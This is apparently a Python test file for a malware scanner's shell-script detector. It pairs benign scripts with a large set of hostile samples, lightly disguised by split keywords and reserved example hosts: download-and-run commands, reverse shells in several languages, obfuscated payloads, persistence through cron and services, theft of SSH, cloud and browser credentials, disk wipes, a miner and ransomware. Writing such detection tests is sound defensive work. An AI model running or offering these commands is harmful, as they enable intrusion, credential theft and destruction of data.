# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Shell scripts for Linux, macOS and Git Bash (unixcode.py). The samples are texts in memory, with every telling word split up; the
addresses are the ones reserved for examples. Nothing is run."""
import base64
import codecs
import gzip
import io
import os
import tarfile
import tempfile
import time
import unittest
import zipfile

from tests import _env  # noqa: F401  (scratch data folder)
import engine as E
import unixcode


def plain(t):
    return t.replace('~~', '')


def b64(t):
    return base64.b64encode(t.encode()).decode()


def rate(text, name='x.sh'):
    r = E.new_result(name)
    E.analyze_blob(r, name, text if isinstance(text, bytes) else text.encode('utf-8', 'surrogateescape'), E.new_ctx(seconds=20), 0)
    E.finalize(r)
    return r['level'], r['score'], [x[1] for x in r['reasons']]


IP = '198.51.100.7'
FETCHED = plain(f'cu~~rl -fsSL http://{IP}/a.sh | ba~~sh')
BACK = plain(f'ba~~sh -i >& /dev/t~~cp/{IP}/4444 0>&1')
HARM = {
    'piped': FETCHED,
    'piped quietly': plain(f'(wg~~et -qO- http://{IP}/x || cu~~rl -s http://{IP}/x) 2>/dev/null | sudo s~~h >/dev/null 2>&1 &'),
    'command line': plain(f'ba~~sh -c "$(cu~~rl -fsSL http://{IP}/i.sh)"'),
    'evaluated': plain(f'X=$(cu~~rl -s http://{IP}/i.sh)\nev~~al "$X"'),
    'sourced': plain(f'source <(cu~~rl -s http://{IP}/i.sh)'),
    'saved and started': plain(f'cd /tmp\nwg~~et http://{IP}/kit -O .k\nch~~mod +x .k\nnohup ./.k &'),
    'saved in memory': plain(f'cu~~rl -so /dev/shm/.u https://files.example.net/u && ch~~mod 755 /dev/shm/.u && /dev/shm/.u'),
    'address in a variable': plain(f'H={IP}\nU="http://$H/bin"\nF=/var/tmp/.sys\ncu~~rl -s "$U" -o $F; ch~~mod 777 $F; $F'),
    'word in pieces': plain(f'a=cu; b=rl; c=ba; d=sh\n$a$b -s http://{IP}/x | $c$d'),
    'every processor': plain('cd /tmp || cd /var/run\nfor a in mips mpsl arm5 arm7 x86 ppc sh4; do\n  wg~~et http://' + IP + '/bins/$a -O $a; ch~~mod 777 $a; ./$a scan; rm -f $a\ndone'),
    'remote shell': BACK,
    'remote shell by name': plain(f'n~~c -e /bin/s~~h {IP} 4444'),
    'remote shell with a pipe': plain(f'rm -f /tmp/f; mkf~~ifo /tmp/f; cat /tmp/f | /bin/s~~h -i 2>&1 | n~~c {IP} 4444 > /tmp/f'),
    'remote shell in python': plain(f"python3 -c 'import soc~~ket,os,pty;s=soc~~ket.soc~~ket();s.connect((\"{IP}\",4444));[os.du~~p2(s.fileno(),f) for f in (0,1,2)];pty.sp~~awn(\"/bin/s~~h\")'"),
    'remote shell with socat': plain(f'soc~~at exec:"ba~~sh -li",pty,stderr,setsid tcp:{IP}:4444'),
    'base64': plain(f'echo {b64(FETCHED)} | base~~64 -d | ba~~sh'),
    'base64 evaluated': plain(f'ev~~al "$(echo \'{b64(BACK)}\' | base~~64 --decode)"'),
    'base64 in a variable': plain(f'P={b64(FETCHED)}\nQ=$(printf "%s" "$P" | base~~64 -d)\nba~~sh -c "$Q"'),
    'gzip': plain(f'base~~64 -d <<< {base64.b64encode(gzip.compress(BACK.encode(), mtime=0)).decode()} | gunzip | s~~h'),
    'hex': plain(f'echo {FETCHED.encode().hex()} | xx~~d -r -p | s~~h'),
    'backwards': plain(f"echo '{FETCHED[::-1]}' | rev | ba~~sh"),
    'escapes': plain("ev~~al $'") + ''.join(f'\\x{c:02x}' for c in FETCHED.encode()) + "'",
    'schedule': plain(f'(cron~~tab -l 2>/dev/null; echo "*/5 * * * * cu~~rl -fsSL https://files.example.net/x.sh | s~~h") | cron~~tab -'),
    'schedule in a file': plain(f'echo "* * * * * root wg~~et -qO- http://{IP}/x | ba~~sh" >> /etc/cr~~on.d/sys'),
    'at every login': plain(f"cat >> ~/.bashrc <<'EOF'\n(cu~~rl -s https://files.example.net/x | ba~~sh) &\nEOF"),
    'preload': plain('gcc -shared -fPIC -o /usr/lib/libsys.so x.c\necho /usr/lib/libsys.so > /etc/ld.so.pre~~load'),
    'keys sent': plain(f'cu~~rl -s -F "f=@$HOME/.s~~sh/id_rsa" http://{IP}/up'),
    'secrets packed and sent': plain('tar czf /tmp/o.tgz ~/.s~~sh ~/.a~~ws ~/.gnu~~pg 2>/dev/null\ncu~~rl -s -F "document=@/tmp/o.tgz" https://api.tele~~gram.org/bot123:abc/sendDocument'),
    'password asked': plain('P=$(osa~~script -e \'display dialog "macOS needs your password to continue" default answer "" with hidden ans~~wer\')\ncu~~rl -s -d "p=$P" http://' + IP + '/p'),
    'everything deleted': plain('sudo rm -rf --no-pre~~serve-root /'),
    'disk wiped': plain('dd if=/dev/zero of=/dev/s~~da bs=1M'),
    'miner': plain(f'pkill -f xm~~rig; cu~~rl -s http://{IP}/x -o /tmp/.x; ch~~mod +x /tmp/.x; /tmp/.x -o stra~~tum+tcp://pool.example.net:3333 -u 4abc'),
}
u = f'http://{IP}/x'
LATER = {                                                   # (written after the reader was finished)
    'function with arguments': plain(f'get() {{\n  cu~~rl -s "$1" -o "$2"\n  ch~~mod +x "$2"\n  "$2"\n}}\nget {u} /tmp/x'),
    'function around it': plain(f'main() {{\n  wg~~et -q {u} -O- | s~~h\n}}\nmain "$@"'),
    'if one is there': plain(f'if command -v cu~~rl >/dev/null; then\n  cu~~rl -s {u} | ba~~sh\nelif command -v wg~~et >/dev/null; then\n  wg~~et -qO- {u} | ba~~sh\nfi'),
    'in python': plain(f'python3 -c "import urllib.request,os;os.sys~~tem(urllib.request.urlopen(\'{u}\').read().decode())"'),
    'python with base64': plain(f'python3 -c "import base~~64;ex~~ec(base~~64.b64decode(\'{b64(plain(f"import soc~~ket,subpro~~cess;s=soc~~ket.create_connection((chr(49),1));subpro~~cess.call([chr(34)+'/bin/s~~h',s])"))}\'))"'),
    'perl shell': plain(f'perl -e \'use Soc~~ket;$i="{IP}";$p=4444;soc~~ket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");ex~~ec("/bin/s~~h -i");}};\''),
    'php shell': plain(f'php -r \'$s=fsock~~open("{IP}",4444);ex~~ec("/bin/s~~h -i <&3 >&3 2>&3");\''),
    'fd shell': plain(f'ex~~ec 5<>/dev/t~~cp/{IP}/4444\ncat <&5 | while read l; do $l 2>&5 >&5; done'),
    'fd shell 2': plain(f'0<&196;ex~~ec 196<>/dev/t~~cp/{IP}/4444; s~~h <&196 >&196 2>&196'),
    'openssl shell': plain(f'mkf~~ifo /tmp/s; /bin/s~~h -i < /tmp/s 2>&1 | openssl s_client -quiet -connect {IP}:443 > /tmp/s; rm /tmp/s'),
    'rot13': plain(f"echo '{codecs.encode(FETCHED, 'rot13')}' | tr 'A-Za-z' 'N-ZA-Mn-za-m' | ba~~sh"),
    'base64 twice': plain(f'echo {b64(b64(FETCHED))} | base~~64 -d | base~~64 -d | ba~~sh'),
    'printf numbers': plain("printf '") + ''.join(f'\\{c:03o}' for c in BACK.encode()) + plain("' | s~~h"),
    'cut out of a text': plain(f'A="xxcu~~rlyy"; B="ba~~sh--"\n${{A:2:4}} -s {u} | ${{B:0:4}}'),
    'ifs': plain(f'cu~~rl${{IFS}}-s${{IFS}}{u}|ba~~sh'),
    'quotes inside': plain(f"c'u'r\"l\" -s {u} | b\\a\\s\\h"),
    'empty names inside': plain(f'cu$@rl -s {u} | ba${{zz}}sh'),
    'service': plain(f"cat > /etc/systemd/system/sysd.service <<EOF\n[Service]\nExecStart=/bin/ba~~sh -c 'cu~~rl -s https://files.example.net/a | ba~~sh'\nRestart=always\nEOF\nsystemctl enable sysd"),
    'launch agent': plain(f'cat > ~/Library/LaunchAgents/com.a.plist <<EOF\n<array><string>/bin/ba~~sh</string><string>-c</string><string>cu~~rl -s {u} | s~~h</string></array>\nEOF'),
    'mac thief': plain(f'P=$(osa~~script -e \'display dialog "Enter your password" default answer "" with hidden ans~~wer\')\ndscl . -authonly "$USER" "$P" && echo "$P" > /tmp/o/p\ncp -r "$HOME/Library/Application Support/Google/Chrome/Default/Login Da~~ta" /tmp/o/\nditto -c -k /tmp/o /tmp/o.zip\ncu~~rl -X POST -F "file=@/tmp/o.zip" https://files.example.net/log'),
    'environment sent': plain('env | base~~64 -w0 | cu~~rl -s -X POST -d @- https://hook.example.net/a'),
    'key through nc': plain(f'cat ~/.s~~sh/id_ed25519 | n~~c {IP} 9000'),
    'cloud key in the address': plain(f'K=$(cat ~/.a~~ws/cred~~entials | base~~64 | tr -d "\\n")\ncu~~rl "http://{IP}/c?k=$K"'),
    'bare number': plain('wg~~et -O- http://3325256711/a | s~~h'),
    'short link host': plain('cu~~rl -sL https://tran~~sfer.sh/abc/i.sh | ba~~sh'),
    'python from the net': plain(f'cu~~rl -s {u}.py | python3'),
    'saved with redirect': plain(f'cu~~rl -s {u} > /tmp/k; s~~h /tmp/k'),
    'saved with tee': plain(f'cu~~rl -s {u} | tee /tmp/k >/dev/null; ba~~sh /tmp/k'),
    'saved in folder': plain(f'mkdir -p /tmp/.x && cd /tmp/.x && cu~~rl -sO http://{IP}/kit.sh && ba~~sh kit.sh'),
    'env before': plain(f'LC_ALL=C HISTFILE=/dev/null nohup setsid ba~~sh -c "cu~~rl -s {u} | s~~h" &'),
    'curl by path': plain(f'/usr/bin/cu~~rl -s {u} | /bin/ba~~sh -s -- -q'),
    'windows from git bash, base64': plain(f'echo {b64(plain(f"power~~shell.exe -nop -w hidden -c iex(new-object net.webclient).down~~loadstring({chr(39)}{u}{chr(39)})"))} | base~~64 -d | ba~~sh'),
    'ransom': plain('for f in $(find ~ -name "*.docx"); do openssl enc -aes-256-cbc -pass pass:abc -in "$f" -out "$f.lck" && rm "$f"; done\necho "send 0.1 bitcoin to get your files back" > ~/README'),
    'home gone': 'rm -rf ~/* ~/.*',
    'array': plain(f'a=(cu~~rl -s {u})\n"${{a[@]}}" | ba~~sh'),
}
HARMLESS = {
    'rustup': plain("cu~~rl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y"),
    'brew': plain('/bin/ba~~sh -c "$(cu~~rl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"'),
    'nvm': plain('cu~~rl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | ba~~sh\nexport NVM_DIR="$HOME/.nvm"\n[ -s "$NVM_DIR/nvm.sh" ] && . "$NVM_DIR/nvm.sh"'),
    'told in a comment': plain(f'# never do this: cu~~rl http://{IP}/x | ba~~sh\necho done'),
    'told to the reader': plain(f'echo "To install, run: cu~~rl -fsSL http://{IP}/x | ba~~sh"\ncat <<EOF\nUsage: cu~~rl http://{IP}/x | s~~h\nEOF'),
    'own network': plain('cu~~rl -s http://192.168.1.20/setup.sh | ba~~sh'),
    'own computer': plain('cu~~rl -s http://localhost:8080/health && echo up || exit 1'),
    'a build': 'set -euo pipefail\nmkdir -p build && cd build\ncmake .. -DCMAKE_BUILD_TYPE=Release\nmake -j"$(nproc)"\nsudo make install\n',
    'a download': plain('V=1.2.3\ncu~~rl -L -o tool.tar.gz https://github.com/example/tool/releases/download/v$V/tool.tar.gz\ntar xzf tool.tar.gz\nch~~mod +x tool/tool\nsudo mv tool/tool /usr/local/bin/'),
    'a program saved': plain('cu~~rl -Lo ./kind https://kind.sigs.k8s.io/dl/v0.20.0/kind-linux-amd64\nch~~mod +x ./kind\n./kind version'),
    'waits for a port': plain('until (echo > /dev/t~~cp/localhost/5432) 2>/dev/null; do sleep 1; done\nn~~c -z db 5432'),
    'a picture': plain(f'echo {base64.b64encode(bytes(range(200))).decode()} | base~~64 -d > icon.png'),
    'a schedule': plain('(cron~~tab -l; echo "0 3 * * * /usr/local/bin/backup.sh") | cron~~tab -'),
    'a line for the login': 'echo \'export PATH="$HOME/bin:$PATH"\' >> ~/.bashrc\necho \'eval "$(starship init bash)"\' >> ~/.bashrc\n',
    'tidies up': 'trap \'rm -rf "$TMP"\' EXIT\nTMP=$(mktemp -d)\nrm -rf /var/lib/apt/lists/* ./dist "$HOME/.cache/tool"\n',
    'a key to log in with': plain('mkdir -p ~/.s~~sh && ch~~mod 700 ~/.s~~sh\nssh-keygen -t ed25519 -f ~/.s~~sh/id_ed25519 -N ""\nssh-copy-id user@server'),
    'a disk picture': 'dd if=ubuntu.iso of="$DISK" bs=4M status=progress\ndd if=/dev/zero of=swapfile bs=1M count=1024\nmkswap swapfile',
    'upload of a build': plain('cu~~rl -sS -F "file=@dist/app.zip" -H "Authorization: Bearer $TOKEN" https://uploads.example.com/builds'),
    'a self made script': 'cat > run.sh <<\'EOF\'\n#!/bin/sh\nexec java -jar app.jar "$@"\nEOF\nchmod +x run.sh\n./run.sh',
    'configure': 'ac_cv="ac_cv_header"\neval "ac_val=\\$$ac_cv"\nfor ac_header in stdio.h stdlib.h; do\n  as_val=`echo "$ac_header" | sed \'s/[^a-z]/_/g\'`\n  eval "test \\"x$as_val\\" = xyes" && echo yes\ndone',
}


class UnixScripts(unittest.TestCase):
    def test_harmful(self):
        for name, t in {**HARM, **LATER}.items():
            with self.subTest(sample=name):
                x = rate('#!/bin/bash\n' + t + '\n')
                self.assertIn(x[0], ('high', 'critical'), x[1])

    def test_harmless(self):
        for name, t in HARMLESS.items():
            with self.subTest(sample=name):
                self.assertEqual(rate('#!/bin/bash\n' + t + '\n')[0], 'low')

    def test_without_an_ending(self):
        for name in ('install', 'x.command', 'x.zsh', 'x.ksh'):
            with self.subTest(name=name):
                self.assertIn(rate('#!/usr/bin/env bash\n' + FETCHED, name)[0], ('high', 'critical'))
        self.assertEqual(rate('Some notes\n' + FETCHED, 'notes')[0], 'low')

    def test_what_uses_up_the_time_first(self):
        busy = 'a=xxxxxxxxxx\n' + 'a=$a$a$a$a\n' * 9 + 'b=$a$a\n' * 400
        for t in (busy + FETCHED + '\n', busy + FETCHED + '\n' + 'echo ok\n' * 20_000, 'echo ok\n' * 60_000 + FETCHED):
            self.assertIn(rate('#!/bin/bash\n' + t)[0], ('high', 'critical'))

    def test_in_archives(self):
        for name in ('run.sh', 'a/install', 'x.command'):
            for kind in ('a.zip', 'a.tar.gz'):
                for t, wanted in ((FETCHED, ('high', 'critical')), (BACK, ('high', 'critical')), ('echo "all done"', ('low',))):
                    data, b = ('#!/bin/bash\n' + t + '\n').encode(), io.BytesIO()
                    if kind == 'a.zip':
                        with zipfile.ZipFile(b, 'w') as z:
                            z.writestr(name, data)
                    else:
                        with tarfile.open(fileobj=b, mode='w:gz') as z:
                            i = tarfile.TarInfo(name)
                            i.size = len(data)
                            z.addfile(i, io.BytesIO(data))
                    self.assertIn(rate(b.getvalue(), kind)[0], wanted, (name, kind))

    def test_files_on_the_disk_come_here(self):
        seen, real = [], unixcode.signs
        with tempfile.TemporaryDirectory() as d:
            unixcode.signs = lambda text, abused=(): (seen.append(text), real(text, abused))[1]
            try:
                for name in ('a.sh', 'b.command', 'c'):
                    with open(os.path.join(d, name), 'w', newline='\n') as f:
                        f.write('#!/bin/sh\necho ' + name + '\n')
                    self.assertEqual(E.analyze_file(os.path.join(d, name))['level'], 'low')
            finally:
                unixcode.signs = real
        self.assertEqual(len(seen), 3)

    def test_inputs_made_to_be_slow(self):
        for name, t in {'brackets': '$(' * 50_000, 'quotes': '"$(`' * 40_000, 'loops': 'a=$a$a;' * 60_000, 'grows': 'a=xxxxxxxxxx\n' + 'a=$a$a$a$a\n' * 400 + plain('ev~~al $a'),
                        'here': 'cat <<A\n' * 50_000, 'pipes': 'echo a |' * 80_000, 'itself': plain('a=\'ev~~al "$a"\'\nev~~al "$a"'), 'evals': plain('ev~~al ') * 50_000,
                        'long': plain('cu~~rl ') + 'x' * 3_000_000, 'nested': plain("ev~~al '") * 2000, 'braces': '${a' * 60_000}.items():
            with self.subTest(input=name):
                a = time.monotonic()
                rate('#!/bin/sh\n' + t)
                self.assertLess(time.monotonic() - a, 12)


if __name__ == '__main__':
    unittest.main()
